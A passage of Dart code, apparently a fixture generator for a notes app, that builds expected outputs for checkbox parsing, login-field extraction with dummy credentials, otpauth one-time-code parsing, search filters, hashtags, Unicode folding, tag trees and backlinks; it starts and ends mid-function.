  final cancel = String.fromCharCode(0xE007F);
  final texts = [
    '',
    'No boxes here',
    'a☐b ✅c❌',
    '☐ Buy milk\n✅ v2 supported at customer\n❌ v1',
    '✅\uFE0F with selector ❌\uFE0E text style ☐\uFE0F\uFE0F two',
    '✅\u200D🔥 joined ✅\uFE0F\u200D🔥 joined too ❌\u200D',
    '☑ a ☒ b ✔ c ✓ d ❎ e',
    'x☐${id('a7k2')} y✅${id('a7k2')} ✅\uFE0E${id('zz00')} ❌${id('0000')}',
    '☐$tags$cancel short ☐${tags}d no cancel ☐$tags\u{E0041}$cancel '
        'capital ${id('a7k2')} alone',
    '`☐` [☐ b](https://x.org/☐) **✅** ~~❌~~',
    '| ☐ c | d |\n| --- | --- |\n| ✅ | `❌` |\n\n> ☐ quoted',
    '😀☐🧠✅\r\n❌\r☐',
    'Ünïcode ☐ Straße ✅ 👩‍👧 ❌',
    'https://x.org/☐ ☐ (https://x.org/✅) ❌',
    '- [ ] milk\n1. [x] ☐ two\n```\n- [X] code\n```\n- `[ ]` x',
  ];
  return {
    'cases': [for (final text in texts) _textBoxesOf(text)],
  };
}

/// What [_textBoxes] holds for the text [text].
Map<String, Object?> _textBoxesOf(String text) {
  String Function() counted() {
    var n = 0;
    return () => (++n).toRadixString(16).padLeft(32, '0');
  }

  int points(String s, int at) => s.substring(0, at).runes.length;
  final plain = TextBoxes.convert(text, newId: counted());
  final markdown = TextBoxes.convert(
    text,
    format: TextFormats.markdown,
    newId: counted(),
  );
  final found = TextBoxes.find(plain);
  final ticks = {
    for (final (i, b) in found.indexed)
      if (i.isOdd)
        b.id: BoxTick(
          state: BoxState.values[(b.state.index + 1) % BoxState.values.length],
          at: DateTime.utc(2026, 1, 1),
          device: 'd',
          own: true,
        ),
  };
  final shown = TextBoxes.shown(plain, ticks);
  return {
    'text': text,
    'plain': plain,
    'markdown': markdown,
    'found': [
      for (final b in TextBoxes.find(text))
        {
          'id': b.id,
          'state': b.state.name,
          'start': points(text, b.start),
          'idStart': points(text, b.idStart),
          'end': points(text, b.end),
        },
    ],
    'shown': shown.text,
    'boxes': [
      for (final b in shown.boxes)
        {
          'id': b.id,
          'state': b.state.name,
          'starting': b.state == b.starting ? null : b.starting.name,
          'start': points(shown.text, b.start),
          'end': points(shown.text, b.end),
          'sourceStart': points(plain, b.sourceStart),
          'idStart': points(plain, b.idStart),
          'sourceEnd': points(plain, b.sourceEnd),
        },
    ],
    'baked': TextBoxes.baked(plain, ticks),
    'strip': TextBoxes.strip(text),
    'visible': TextFormats.visible(TextFormats.markdown, markdown),
  };
}

/// The boxes of every Note of [store] and of each of its Sections
/// (ADR 0035): the text as stored, as it shows and reads, and each box
/// with its offsets in code points, its latest tick and its history.
Map<String, Object?> _boxesOf(Store store) {
  final notes = Notes(store);
  final boxes = Boxes(store);
  int points(String s, int at) => s.substring(0, at).runes.length;
  Map<String, Object?> tick(BoxTick t) => {
    'at': t.at.toUtc().toIso8601String(),
    'device': t.device,
    'own': t.own,
    'state': t.state.name,
  };
  Map<String, Object?> text(
    String id,
    String source,
    String shown,
    String visible,
    List<ShownBox> list,
  ) => {
    'id': id,
    'text': source,
    'shown': shown,
    'visible': visible,
    'boxes': [
      for (final b in list)
        {
          'id': b.id,
          'state': b.state.name,
          'starting': b.starting.name,
          'start': points(shown, b.start),
          'end': points(shown, b.end),
          'sourceStart': points(source, b.sourceStart),
          'idStart': points(source, b.idStart),
          'sourceEnd': points(source, b.sourceEnd),
          'last': switch (b.last) {
            final t? => tick(t),
            null => null,
          },
          'history': [for (final t in boxes.history(id, b.id)) tick(t)],
        },
    ],
  };
  final ids = store.entitiesOfType(NoteKeys.typeNote)..sort();
  return {
    'notes': [
      for (final id in ids)
        if (notes.byId(id) case final n?) ...[
          text(n.id, n.text, n.shownText, n.visibleText, n.boxes),
          for (final s in notes.sections(id))
            text(s.id, s.text, s.shownText, s.visibleText, s.boxes),
        ],
    ],
  };
}

/// The History of every Note of [store] (#193), newest first: each
/// change with its kind, its values, the format of its text, who made it
/// and whether this Device may use its text again.
Map<String, Object?> _noteHistory(Store store) {
  final history = NoteHistory(store);
  final ids = store.entitiesOfType(NoteKeys.typeNote)..sort();
  return {
    'notes': [
      for (final id in ids)
        {
          'id': id,
          'history': [
            for (final c in history.of(id))
              {
                'at': c.at.toUtc().toIso8601String(),
                'entity': c.entity,
                'kind': c.kind.name,
                'before': c.before,
                'after': c.after,
                'format': c.format,
                'by': c.by?.name,
                'mayUse': history.mayUse(id, c),
              },
          ],
        },
    ],
  };
}

/// Tags in texts (ADR 0032): for each text the tags found, each as
/// written, as searched and where it lies, counted in code points, so
/// that the cores' UTF-16 and UTF-8 offsets compare.
/// Logins read from texts and written back (obf-1195, ADR 0064): for
/// each text, plain or formatted, the Login it becomes and the text it
/// goes back to, read again; Logins given field by field written back;
/// and the characters a password is made of.
Map<String, Object?> _logins() {
  const texts = [
    (
      'Amazon\nuser: emil@example.org\nPass: geheim 42\n'
          'https://www.amazon.de/login\nCustomer 123',
      false,
    ),
    ('Mail\nuser: emil, pass: link->locked/emailpass.md', false),
    ('X\npw: a, b, c\nUSER:emil ,  PASSWORD : x, y', false),
    (
      'Bank\nBenutzername: 4711\nKENNWORT: x y\napp: de.bank.app\n'
          'url: bank.de\notpauth://totp/Bank?secret=ABC\nTOTP: otpauth://x',
      false,
    ),
    (
      'X\n\npass: one\nnote: two\npass: two\nuser:\nuser: a, pass: b\n\n',
      false,
    ),
    (
      'androidapp://org.example\nhttps://user@WWW.example.org:8080/a?b\n'
          'user: x',
      false,
    ),
    ('user: x', false),
    ('Site\r\nuser: x\r\n\r\nDesc\rmore', false),
    (
      'Café\nBENUTZER: Zoë\nPasswort: ÄÖü ß\nhttps://café.example/ü\nNotiz',
      false,
    ),
    ('\n\n  Wiki  \n User :  bob \npw:\tsecret\t\n', false),
    ('https://a.example.\nwww.b.example\nhttps://c.example/x y', false),
    ('# Shop\n**pass:** ||a\\*b||\n- user: emil\n> https://shop.example', true),
    ('Notes\n`user: code`\npass: p|q\nurl: a_b.example\n1. text', true),
    ('', false),
  ];
  Map<String, Object?> fields(LoginOfText m) => {
    'name': m.name,
    'description': m.description,
    'username': m.username,
    'password': m.password,
    'addresses': m.addresses,
    'oneTimeCode': m.oneTimeCode,
  };
  Login loginOf(LoginOfText m) => Login(
    noteId: 'note:x',
    username: m.username,
    password: m.password,
    addresses: m.addresses,
    oneTimeCode: m.oneTimeCode,
  );
  const given = Login(
    noteId: 'note:x',
    username: 'a|b *c*',
    password: ' pw ',
    addresses: ['androidapp://a.b', 'bank.de', 'https://x.example/a_b*c'],
    oneTimeCode: 'otpauth://totp/X?secret=A_B',
  );
  return {
    'cases': [
      for (final (text, markdown) in texts)
        {
          'text': text,
          'markdown': markdown,
          'made': fields(loginOfText(text, markdown: markdown)),
          'back': loginPlainText(
            loginOfText(text, markdown: markdown).text,
            loginOf(loginOfText(text, markdown: markdown)),
            format: markdown ? TextFormats.markdown : TextFormats.plain,
          ),
          'again': fields(
            loginOfText(
              loginPlainText(
                loginOfText(text, markdown: markdown).text,
                loginOf(loginOfText(text, markdown: markdown)),
                format: markdown ? TextFormats.markdown : TextFormats.plain,
              ),
              markdown: markdown,
            ),
          ),
        },
    ],
    'given': [
      for (final format in [
        TextFormats.plain,
        TextFormats.markdown,
        TextFormats.code,
      ])
        {
          'text': 'Site\nDesc',
          'format': format,
          'login': {
            'username': given.username,
            'password': given.password,
            'addresses': given.addresses,
            'oneTimeCode': given.oneTimeCode,
          },
          'back': loginPlainText('Site\nDesc', given, format: format),
        },
    ],
    'passwords': {
      'letters': PasswordRules.letterChars,
      'digits': PasswordRules.digitChars,
      'signs': PasswordRules.signChars,
      'defaultLength': PasswordRules.defaultLength,
      'minLength': PasswordRules.minLength,
      'maxLength': PasswordRules.maxLength,
    },
  };
}

/// One-time codes (obf-1196, ADR 0064): links and secrets alone as
/// read or refused, each read one with its code and the seconds it still
/// holds at held times; and the links kept for what is typed or scanned.
Map<String, Object?> _oneTimeCodes() {
  const seeds = {
    'SHA1': 'GEZDGNBVGY3TQOJQGEZDGNBVGY3TQOJQ',
    'SHA256': 'GEZDGNBVGY3TQOJQGEZDGNBVGY3TQOJQGEZDGNBVGY3TQOJQGEZA====',
    'SHA512':
        'GEZDGNBVGY3TQOJQGEZDGNBVGY3TQOJQGEZDGNBVGY3TQOJQGEZDGNBVGY3TQOJQ'
        'GEZDGNBVGY3TQOJQGEZDGNBVGY3TQOJQGEZDGNA=',
  };
  final values = [
    for (final MapEntry(key: algorithm, value: seed) in seeds.entries)
      'otpauth://totp/RFC?secret=$seed&algorithm=$algorithm&digits=8',
    'otpauth://totp/ACME%20Co:john.doe%40email.com?'
        'secret=HXDMVJECJJWSRB3HWIZR4IFUGFTMXBOZ&issuer=ACME%20Co&'
        'algorithm=SHA1&digits=6&period=30',
    'otpauth://totp/Big+Bank:emil?secret=JBSWY3DP&issuer=Big+Bank',
    'otpauth://totp/X?secret=JBSWY3DP&secret=GEZDGNBV&digits=8&digits=6',
    'OTPAUTH://TOTP/x?SECRET=jbswy3dp&ALGORITHM=Sha512&Digits=8&PERIOD=15',
    'otpauth://totp/X?&&secret=JBSWY3DP&issuer=&algorithm=&digits=&period=',
    'otpauth://totp/Bank%3A%20%20emil%20?secret=OTTERSECRET#frag',
    'otpauth://totp/Caf%C3%A9:Zo%C3%AB?secret=JBSWY3DPEE======',
    'otpauth://totp/Café: Zoë ?secret=jbsw y3dp&period=60',
    'otpauth://totp?secret=JBSWY3DP&period=300',
    'otpauth://totp/?secret=JBSWY3DP&period=1',
    'otpauth://totp/Bank?secret=ABC',
    'otpauth://totp/Bank?secret=JBSWY3DP',
    'otpauth://totp/Bank?secret=OTTERSECRET',
    'otpauth://totp/%E2%82?secret=JBSWY3DP',
    'otpauth://totp/%ED%A0%80?secret=JBSWY3DP',
    'otpauth://totp/%EF%BB%BFBank:emil?secret=JBSWY3DP',
    'otpauth://totp/\uFEFFBank?secret=JBSWY3DP',
    'otpauth://totp/X?%EF%BB%BFsecret=JBSWY3DP',
    'otpauth://totp/X?secret=%EF%BB%BFJBSWY3DP&issuer=A%EF%BB%BFB',
    'otpauth://totp/X?secret=JBSW%0AY3DP',
    'otpauth://totp/X?secret=JBSWY3DP&issuer=%G1',
    'otpauth://totp/X?secret=JBSWY3DP&algorithm=SHA384',
    'otpauth://totp/X?secret=JBSWY3DP&algorithm=SHA-1',
    'otpauth://totp/X?secret=JBSWY3DP&digits=7',
    'otpauth://totp/X?secret=JBSWY3DP&digits=06',
    'otpauth://totp/X?secret=JBSWY3DP&digits=0x8',
    'otpauth://totp/X?secret=JBSWY3DP&period=0',
    'otpauth://totp/X?secret=JBSWY3DP&period=301',
    'otpauth://totp/X?secret=JBSWY3DP&period=1e2',
    'otpauth://totp/X?secret=JBSWY3DP&period=9999999999',
    'otpauth://totp/X?secret=',
    'otpauth://totp/X',
    'otpauth://totp/X?secret=A_B',
    'otpauth://totp/X?secret=====',
    'otpauth://totp/X?secret=JB=SW',
    'otpauth://hotp/X?secret=JBSWY3DP&counter=1',
    'otpauth://x',
    'otpauth://',
    'JBSWY3DPEHPK3PXP',
    ' gezd gnbv gy3t qojq ',
    ' JBSWY3DP　',
    'JBSW-Y3DP',
    'user:pass',
    'https://example.org/?secret=JBSWY3DP',
    '',
  ];
  const times = [0, 59, 1111111109, 1234567890, 1765432109, 20000000000];
  const typed = [
    ('JBSWY3DPEHPK3PXP', 'Bank'),
    (' jbsw y3dp= ', 'Bank: Giro & Co ü'),
    ('JBSWY3DP', ''),
    ('JBSWY3DP', 'a/b?c#d+e~f_g.h-i'),
    ('JBSWY3DP', '😀 Ω'),
    ('  otpauth://totp/X?secret=JBSWY3DP&image=x ', 'Bank'),
    ('otpauth://totp/X?secret=JBSW\nY3DP', 'Bank'),
    ('JBSW\nY3DP', 'Bank'),
    ('otpauth://hotp/X?secret=JBSWY3DP', 'Bank'),
    ('JBSW 1', 'Bank'),
    ('', 'Bank'),
  ];
  Map<String, Object?> read(String value) {
    try {
      final code = OneTimeCode.parse(value);
      return {
        'value': value,
        'issuer': code.issuer,
        'account': code.account,
        'algorithm': code.algorithm.linkName,
        'digits': code.digits,
        'period': code.period,
        'codes': [
          for (final t in times)
            {
              'at': t,
              'code': code.code(
                DateTime.fromMillisecondsSinceEpoch(t * 1000, isUtc: true),
              ),
              'secondsLeft': code.secondsLeft(
                DateTime.fromMillisecondsSinceEpoch(t * 1000, isUtc: true),
              ),
            },
        ],
      };
    } on OneTimeCodeRefused catch (e) {
      return {'value': value, 'problem': e.problem.name};
    }
  }

  Map<String, Object?> linked(String typed, String label) {
    try {
      return {
        'typed': typed,
        'label': label,
        'link': OneTimeCode.linkOf(typed, label: label),
      };
    } on OneTimeCodeRefused catch (e) {
      return {'typed': typed, 'label': label, 'problem': e.problem.name};
    }
  }

  return {
    'read': [for (final value in values) read(value)],
    'links': [for (final (text, label) in typed) linked(text, label)],
  };
}

/// The filters of a search (obf-1299, obf-1360): each language's filter
/// words and word of each Kind, the names the queries may name, and
/// queries read into their filters and their words.
Map<String, Object?> _kindFilters() {
  const names = (
    areas: ['Car', 'Work', 'Old car', 'Müll, Kram'],
    topics: ['People', 'Straße'],
    tags: ['life', 'life/health', 'garten'],
  );
  final known = FilterNames(
    areas: {
      for (final name in names.areas) name: {Findings.fold(name)},
    },
    topics: {
      for (final name in names.topics) name: {Findings.fold(name)},
    },
    tags: {for (final tag in names.tags) Findings.fold(tag)},
  );
  const queries = [
    '',
    '+kind:login',
    '  -kind:tally  ',
    '+kind:login bank',
    'bank +kind:login',
    'my  bank +kind:login card -area:Car x  y',
    '+kind:login,tally',
    '+art:zugang',
    '+Kind:Login',
    '+ART:Einkaufsliste milch',
    '+art:login',
    '+kind:zugang',
    '+kind:plainnote',
    '+art:einfachenotiz',
    '+kind:session +art:einheit',
    '+kind:login -kind:tally',
    '+kind:login +art:konto',
    '+kind:frog +kind:tally',
    '-area:Car,Work -topic:People',
    '+area:"Old car",Work milk',
    '+area:\u201eOld car\u201c',
    '+area:\u201cOld car\u201d',
    '+area:"Car"',
    '+area:"Müll, Kram"',
    '+bereich:CAR',
    '+thema:Strasse',
    '+tag:#Life/Health',
    '-wort:life',
    '+tag:LIFE,garten -tag:life/health',
    '+area:"Old car +kind:login',
    'kind:login',
    'area:Car',
    '+kind:frog',
    '+kind:login,frog',
    '+area:Boat',
    '+topic:Car',
    '+tag:nothing',
    '+tag:#',
    '+kind:',
    '+kind: login',
    '+kind:login,',
    '+kind:,login',
    '+area:"Old car',
    '+area:""',
    '+area:"Old car"x',
    '+colour:red',
    '+kind login',
    '+49 170 1234',
    '-5',
    '+',
    '- milk',
    'x+kind:login',
    '#+kind:login',
    '"Old car"',
    '+kind:login\tbank\u00a0card\u3000x',
    '\u0085+kind:login\u2028bank',
    '\ufeff+kind:login',
    '+kind:l\u00f6gin',
    '+KIND:SHOPPINGLIST',
  ];
  return {
    'languages': {
      for (final MapEntry(key: language, value: (:fields, :kinds))
          in SearchFilters.languages.entries)
        language: {
          'fields': {
            for (final MapEntry(:key, :value) in fields.entries)
              key.name: value,
          },
          'words': {
            for (final MapEntry(:key, :value) in kinds.entries) key.name: value,
          },
          'typed': {
            for (final kind in NoteKind.values)
              kind.name: SearchFilters.typed(kind, language),
          },
        },
    },
    'names': {'areas': names.areas, 'topics': names.topics, 'tags': names.tags},
    'cases': [
      for (final query in queries)
        if (SearchFilters.parse(query, known) case final read)
          {
            'filters': [
              for (final filter in read.filters)
                {
                  'field': filter.field.name,
                  'include': filter.include,
                  'kinds': [for (final kind in filter.kinds) kind.name],
                  'values': filter.values,
                },
            ],
            'query': query,
            'words': read.words,
          },
    ],
  };
}

Map<String, Object?> _textTags() {
  const texts = [
    '',
    '#',
    '#Garten',
    'water the beans #Garten',
    '#Garten water the beans\nsee #urlaub2026 and #to_do',
    '#Müll #Straße #ÄRGER #日記 #дача #𝔸x #İzmir #ΟΔΟΣ #ǅx',
    '#garten. #garten, (#garten) "#garten"! #garten🌱 „#h“ *#i* 🌱#j',
    '#a#b #c/d #e\'s',
    // Nested tags (#267): a / inside, each part starting as a tag does.
    '#life/health/back #Life/Work #a/ #a-/ #a/- #a/-b #a//b #a/b#c '
        '(#a/b). #a-/b #İzmir/ΟΔΟΣ/𝔸x',
    '#/a #1/2 #2024/05 #q1/2026 #2026/q1 x/#a https://example.org/#top/a '
        'page.html#a/b #a/#b #a/b/',
    '#to-do #Garten- und Balkonpflanzen #a-- #-a #- #--',
    '#1 issue #126 #2024 #_ #1_2 #² #v2 #2024plan #3d #Ⅻ',
    '# Heading\n## Part\n#\n##double ###three # ',
    'C# F#m x#a 1#a _#a -#a https://example.org/#top page.html#anchor '
        '\\#escaped &#x27;',
    '\t#a\n#b\r\n#c\u00a0#d\u3000#e\r#f\u2028#g',
    '#Mu\u0308ll #Müll é#x e\u0301#y',
    '☐ #call mum\n✅#done\n- ❌ #later',
    '🧠 #𝔸 👩‍👧 #Familie',
  ];
  return {
    'cases': [
      for (final text in texts)
        {
          'tags': [
            for (final t in TextTags.find(text))
              {
                'end': text.substring(0, t.end).runes.length,
                'start': text.substring(0, t.start).runes.length,
                'tag': t.tag,
                'written': text.substring(t.start, t.end),
              },
          ],
          'text': text,
        },
    ],
  };
}

/// Folding and the places of a query (obf-1047): what every character
/// that does not fold to itself folds to, by its code point, and some
/// words; then for texts in each format and queries the places found,
/// counted in code points, so that the cores' UTF-16 and UTF-8 offsets
/// compare.
Map<String, Object?> _findings() {
  const words = [
    'Müller',
    'MÜLLER',
    'Müller',
    'Straße',
    'STRASSE',
    'ẞ',
    'Ærø Œuvre',
    'İzmir',
    'ΟΔΟΣ Ελλάδα',
    'Łódź Đorđe',
    'ﬃ K',
    'Ǆemal',
    '🧠 日記 𝔸',
    'é̂',
    '́',
  ];
  final long = [for (var i = 0; i < 40; i++) 'word$i'].join(' ');
  final word = 'x' * 100;
  final cases = [
    (
      'Call Herr Müller\nthen muller again, MULLER',
      TextFormats.plain,
      ' muller ',
    ),
    ('Straße strasse STRASSE', TextFormats.plain, 'strasse'),
    ('Straße', TextFormats.plain, 's'),
    ('Müller und Müller', TextFormats.plain, 'mu'),
    ('🧠 Grüße 𝔸 grusse\r\nGRÜSSE\rgrüsse', TextFormats.plain, 'grusse'),
    ('', TextFormats.plain, 'a'),
    ('abc', TextFormats.plain, '   '),
    ('é', TextFormats.plain, '́'),
    (long, TextFormats.plain, 'word20'),
    (long, TextFormats.plain, 'word1'),
    ('  $long  ', TextFormats.plain, 'word39'),
    ('a $word b', TextFormats.plain, 'x' * 90),
    ('#Müll und #mull', TextFormats.plain, '#mull'),
    ('fn main() {\n  let straße = 1;\n}', TextFormats.code, 'strasse'),
    ('**Müller**', 'later', 'muller'),
    (
      '# Title\n**Mül**ler and \\*star\\* and `co de`',
      TextFormats.markdown,
      'muller',
    ),
    (
      '# Title\n**Mül**ler and \\*star\\* and `co de`',
      TextFormats.markdown,
      '*star*',
    ),
    (
      '# Title\n**Mül**ler and \\*star\\* and `co de`',
      TextFormats.markdown,
      'co de',
    ),
    (
      '# Title\n**Mül**ler and \\*star\\* and `co de`',
      TextFormats.markdown,
      '#',
    ),
    (
      '- Müller\n> Müller\n## Müller\n1. Müller\n  - *Mü*_ller_',
      TextFormats.markdown,
      'muller',
    ),
    (
      '[Müller](https://example.org/muller) and `` `Müller` ``',
      TextFormats.markdown,
      'muller',
    ),
    ('```\nMüller\n```\nMüller', TextFormats.markdown, 'muller'),
    ('☐ Müller ✅ done', TextFormats.markdown, '☐ m'),
    (
      'Before\n\n| a | b |\n| --- | --- |\n| x | y |\n\n'
          '| Name | City |\n| --- | --- |\n| Ann | Köln |\n| Bo | Graz `\\|` |',
      TextFormats.markdown,
      'koln',
    ),
    (
      'Before\n\n| a | b |\n| --- | --- |\n| x | y |\n\n'
          '| Name | City |\n| --- | --- |\n| Ann | Köln |\n| Bo | Graz `\\|` |',
      TextFormats.markdown,
      'ann kö',
    ),
    (
      'Before\n\n| a | b |\n| --- | --- |\n| x | y |\n\n'
          '| Name | City |\n| --- | --- |\n| Ann | Köln |\n| Bo | Graz `\\|` |',
      TextFormats.markdown,
      'graz |',
    ),
    (
      'Before\n\n| a | b |\n| --- | --- |\n| x | y |\n\n'
          '| Name | City |\n| --- | --- |\n| Ann | Köln |\n| Bo | Graz `\\|` |',
      TextFormats.markdown,
      '---',
    ),
    (
      'Before\n\n| a | b |\n| --- | --- |\n| x | y |\n\n'
          '| Name | City |\n| --- | --- |\n| Ann | Köln |\n| Bo | Graz `\\|` |',
      TextFormats.markdown,
      'a',
    ),
    (
      '${MarkdownTables.headingColumnLine}\n| a | b |\n|---|---|\n'
          '| Müller | x |',
      TextFormats.markdown,
      'muller',
    ),
    (
      '| a |  | c |\n|---|---|---|\n| x |  | Müller |',
      TextFormats.markdown,
      'x muller',
    ),
    ('| a\\|b |\n|---|\n| c |', TextFormats.markdown, 'a|b'),
    ('Straße\r\n**STRASSE**\rstraße', TextFormats.markdown, 'strasse'),
    // Covered text (obf-1190): found, its context showing it as dots, the
    // place all of them when it lies in them.
    ('Bank ||pin 4711|| at the **desk**', TextFormats.markdown, '4711'),
    ('Bank ||pin 4711|| at the **desk**', TextFormats.markdown, 'bank pin'),
    ('Bank ||pin 4711|| at the **desk**', TextFormats.markdown, '4711 at'),
    ('Bank ||pin 4711|| at the **desk**', TextFormats.markdown, 'desk'),
    ('||a1|| and **||b2||**', TextFormats.markdown, 'a1 and b2'),
    ('||🧠 Grüße|| x', TextFormats.markdown, 'grusse'),
    ('$long ||word40 geheim||', TextFormats.markdown, 'geheim'),
    ('$long ||word40 geheim||', TextFormats.markdown, 'word3'),
  ];
  int points(String text, int at) => text.substring(0, at).runes.length;
  return {
    'folding': {
      for (var c = 0; c <= 0x10FFFF; c++)
        if ((c < 0xD800 || c >= 0xE000) &&
            Findings.fold(String.fromCharCode(c)) != String.fromCharCode(c))
          c.toRadixString(16).toUpperCase().padLeft(4, '0'): Findings.fold(
            String.fromCharCode(c),
          ),
    },
    'words': [
      for (final w in words) {'folded': Findings.fold(w), 'text': w},
    ],
    'cases': [
      for (final (text, format, query) in cases)
        {
          'findings': [
            for (final f in Findings.inText(text, format, query))
              {
                'cell': switch (f.cell) {
                  null => null,
                  final cell => {
                    'column': cell.column,
                    'row': cell.row,
                    'table': cell.table,
                    'tableStart': points(text, cell.tableStart),
                  },
                },
                'context': f.context,
                'contextEnd': points(f.context, f.contextEnd),
                'contextStart': points(f.context, f.contextStart),
                'end': points(text, f.end),
                'line': f.line,
                'start': points(text, f.start),
              },
          ],
          'format': format,
          'query': query,
          'text': text,
        },
    ],
  };
}

/// The tag tree (#267): the Areas made, the Notes captured, each with its
/// format, the Area it is filed into by its index, its Amends, the one it
/// is merged into and whether it is trashed, then the tree read from them
/// and the suggestions for what is typed, with nothing closed and with
/// the Areas of `closed` closed.
Map<String, Object?> _tagTree() {
  const areas = ['Locked', 'Open'];
  const shut = ['Locked'];
  const captured = [
    {'text': '#Life/Health/back pain\n#life/work and #life/work'},
    {
      'text': 'Physio #life/health/Back #garten',
      'amends': ['then #Life/health', '#life/health/knee'],
    },
    {
      'text': '**#Life/Health** `#code/x` [#label](https://x.org/#dest)',
      'format': TextFormats.markdown,
    },
    {'text': '#code/a #script', 'format': TextFormats.code},
    {'text': 'gone #trash/x', 'trashed': true},
    {'text': 'merged #merged/in #garten', 'into': 1},
    {'text': '#Garten #GARTEN/beet #İzmir/ΟΔΟΣ #𝔸x/y'},
    {'text': 'https://example.org/#top #a//b #a/-c C# #b/'},
    {'text': '#GARTEN/geheim #secret #LIFE', 'area': 0},
    // Merged into a Note of a closed Area, closed with it, and the other
    // way round, open with its Note.
    {'text': 'Physio #LIFE/health', 'area': 1, 'into': 8},
    {'text': '#LIFE/home #garten/beet', 'area': 1},
    {'text': 'open #Life/health/back', 'area': 0, 'into': 10},
  ];
  const typed = [
    '#',
    '#l',
    '#LIFE/',
    '#life/health/b',
    '#g',
    'garten',
    '#i',
    '#izmir/οδοσ',
    '#x',
  ];
  var at = DateTime.utc(2026, 11, 12, 8);
  final store = Store.inMemory(
    clock: () => at,
    newKey: () => SigningKey.fromSeed(_seed),
  );
  try {
    final notes = Notes(store);
    final places = Places(store);
    final areaIds = [for (final name in areas) places.addArea(name).id];
    final ids = <String>[];
    for (final note in captured) {
      at = at.add(const Duration(minutes: 1));
      final format = note['format'] as String? ?? TextFormats.plain;
      final place = switch (note['area']) {
        final int i => areaIds[i],
        _ => null,
      };
      final id = notes
          .capture(note['text'] as String, format: format, place: place)
          .id;
      ids.add(id);
      for (final amend in note['amends'] as List<String>? ?? const <String>[]) {
        at = at.add(const Duration(minutes: 1));
        notes.amend(id, amend);
      }
    }
    for (final (i, note) in captured.indexed) {
      if (note['into'] case final int into) notes.merge(ids[i], ids[into]);
      if (note['trashed'] == true) notes.trash(ids[i]);
    }
    Object? node(TagNode n) => {
      'children': [for (final c in n.children) node(c)],
      'name': n.name,
      'notes': n.notes,
      'tag': n.tag,
    };
    final tree = TagTree(store);
    final closed = {
      for (final (i, name) in areas.indexed)
        if (shut.contains(name)) areaIds[i],
    };
    return {
      'areas': areas,
      'closed': {
        'areas': shut,
        'suggestions': {
          for (final t in typed)
            t: [for (final n in tree.suggestions(t, closed: closed)) n.tag],
        },
        'tree': [for (final n in tree.tree(closed: closed)) node(n)],
      },
      'notes': captured,
      'suggestions': {
        for (final t in typed) t: [for (final n in tree.suggestions(t)) n.tag],
      },
      'tree': [for (final n in tree.tree()) node(n)],
    };
  } finally {
    store.close();
  }
}

/// The Notes that link to a Note (obf-1035): the Areas made, the Notes
/// captured, each with its format, the Area it is filed into by its
/// index, the one it is merged into and whether it is trashed, then its
/// Amends once every Note is captured. In a text `{n}` is the app link to
/// the `n`th Note, `{^n}` the same with its scheme in capitals and `{%n}`
/// with the `:` of its id %-encoded; a Note's own text links only to
/// those captured before it. Then for each Note the indexes of the Notes
/// linking to it, with nothing closed and with the Areas of `closed`
/// closed.
Map<String, Object?> _backlinks() {
  const areas = ['Locked', 'Open'];
  const shut = ['Locked'];
  const md = TextFormats.markdown;
  const captured = [
    {
      'text': 'Ann',
      'amends': [
        {'text': 'Myself: [Ann]({0})', 'format': md},
      ],
    },
    {'text': 'Call [Ann]({0})', 'format': md},
    {
      'text': 'Groceries',
      'amends': [
        {'text': '**[Ann]({0})** and [Bea]({3})', 'format': md},
      ],
    },
    {'text': '| Who |\n| --- |\n| [Ann]({^0}) |', 'format': md},
    {'text': 'Plain [Ann]({0})'},
    {'text': '[Ann]({0})', 'format': TextFormats.code},
    {'text': '`[Ann]({0})` and [Ann](https://example.org)', 'format': md},
    {'text': 'Locked [Ann]({%0})', 'format': md, 'area': 0},
    {'text': 'Gone [Ann]({0})', 'format': md, 'trashed': true},
    {'text': 'Household', 'area': 1},
    {'text': 'Merged [Bea]({3})', 'format': md, 'into': 9},
    {'text': 'Twice [Ann]({0}) and *[Ann]({0})*', 'format': md, 'area': 1},
    {'text': 'Into locked [Bea]({3})', 'format': md, 'into': 7},
  ];
  var at = DateTime.utc(2026, 11, 12, 8);
  final store = Store.inMemory(
    clock: () => at,
    newKey: () => SigningKey.fromSeed(_seed),
  );
  try {
    final notes = Notes(store);
    final places = Places(store);
    final areaIds = [for (final name in areas) places.addArea(name).id];
    final ids = <String>[];
    String written(String text) =>
        text.replaceAllMapped(RegExp(r'\{([\^%]?)(\d+)\}'), (m) {
          final id = ids[int.parse(m[2]!)];
          final url = AppLink(AppLinkKind.note, id).url;
          return switch (m[1]) {
            '^' => url.replaceFirst(AppLink.scheme, 'OLDBRAINFIX://'),
            '%' => '${AppLink.scheme}note/${id.replaceAll(':', '%3A')}',
            _ => url,
          };
        });
    for (final note in captured) {
      at = at.add(const Duration(minutes: 1));
      final place = switch (note['area']) {
        final int i => areaIds[i],
        _ => null,
      };
      ids.add(
        notes
            .capture(
              written(note['text'] as String),
              format: note['format'] as String? ?? TextFormats.plain,
              place: place,
            )
            .id,
      );
    }
    for (final (i, note) in captured.indexed) {
      final amends = note['amends'] as List<Map<String, String>>? ?? const [];
      for (final amend in amends) {
        at = at.add(const Duration(minutes: 1));
        notes.amend(
          ids[i],
          written(amend['text']!),
          format: amend['format'] ?? TextFormats.plain,
        );
      }
    }
    for (final (i, note) in captured.indexed) {
      if (note['into'] case final int into) notes.merge(ids[i], ids[into]);
      if (note['trashed'] == true) notes.trash(ids[i]);
    }
    final closed = {
      for (final (i, name) in areas.indexed)
        if (shut.contains(name)) areaIds[i],
    };
    final backlinks = Backlinks(store);
    List<List<int>> linking(Set<String> closed) => [
      for (final id in ids)
        [
          for (final note in backlinks.to(id, closed: closed))
            ids.indexOf(note.id),
        ],
    ];
    return {
      'areas': areas,
      'closed': {'areas': shut, 'linking': linking(closed)},
      'linking': linking(const {}),
      'notes': captured,
    };
  } finally {
    store.close();
  }
}

/// The UTC wall clock: a day as UTC has it.
DateTime _utcWall(DateTime utc) => utc;

/// The Heads-ups the Routine editor offers (obf-1087): its list per
/// schedule, the units a custom one is given in and the most of each,
/// and the minutes a number of a unit makes or none, at the edges; then
/// offsets as stored, read and written back.
/// The month calendar: which schedules are due more than once a week,
/// and what lies on which day of November 2026; then with pauses
/// (obf-1378) what lies on which day, each Routine's next Occurrences
/// and those of edits of them, on the UTC wall clock.
Map<String, Object?> _monthMarks() {
  Map<String, Object?> shown(
    String name,
    String start,
    List<String> times,
    String? rule,
  ) => {'name': name, 'start': start, 'times': times, 'rule': rule};
  Schedule schedule(Map<String, Object?> c) => Schedule(
    start: Day.tryParse(c['start'] as String) ?? Day(2026, 11, 2),
    times: [
